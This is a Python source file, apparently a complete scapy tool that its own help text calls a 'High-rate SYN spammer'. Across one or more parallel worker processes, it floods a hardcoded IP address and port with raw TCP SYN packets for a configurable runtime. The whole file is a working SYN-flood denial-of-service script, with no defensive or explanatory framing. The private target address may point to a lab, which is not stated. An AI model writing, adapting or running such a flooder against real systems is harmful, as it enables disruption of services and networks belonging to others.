from scapy.all import Raw, conf, arping, L3RawSocket, get_if_list
from scapy.layers.inet import IP, TCP
import time
import argparse
import multiprocessing as mp

DEFAULT_RUNTIME = 5
TARGET_IP = "10.0.0.3"
GATEWAY_IP = "192.168.0.254"
TARGET_PORT = 80
MESSAGE = "hello"
conf.verb = 0


def worker(runtime: float, iface: str, out_q: mp.Queue):
    if iface:
        conf.iface = iface

    try:
        arping(GATEWAY_IP, verbose=0, timeout=0.2, iface=conf.iface)
    except Exception:
        pass

    try:
        s = L3RawSocket(iface=conf.iface)
    except Exception:
        s = L3RawSocket()

    pkt = IP(dst=TARGET_IP) / TCP(dport=TARGET_PORT, flags="S") / Raw(load=MESSAGE)

    start = time.time()
    cnt = 0
    while True:
        if time.time() - start > runtime:
            break
        s.send(pkt)
        cnt += 1

    try:
        out_q.put(cnt)
    except Exception:
        pass


def main():
    parser = argparse.ArgumentParser(description="High-rate SYN spammer")
    parser.add_argument("--runtime", type=float, default=DEFAULT_RUNTIME)
    parser.add_argument("--workers", type=int, default=1)
    parser.add_argument("--iface", type=str, default="")
    args = parser.parse_args()

    iface = args.iface.strip()
    if iface and iface not in get_if_list():
        iface = ""

    if args.workers <= 1:
        q = mp.Queue()
        worker(args.runtime, iface, q)
        # Try to get count if available
        try:
            print(q.get_nowait())
        except Exception:
            pass
        return

    q = mp.Queue()
    procs = [mp.Process(target=worker, args=(args.runtime, iface, q)) for _ in range(args.workers)]
    for p in procs:
        p.start()
    for p in procs:
        p.join()

    total = 0
    while not q.empty():
        try:
            total += q.get_nowait()
        except Exception:
            break
    print(total)


if __name__ == "__main__":
    main()
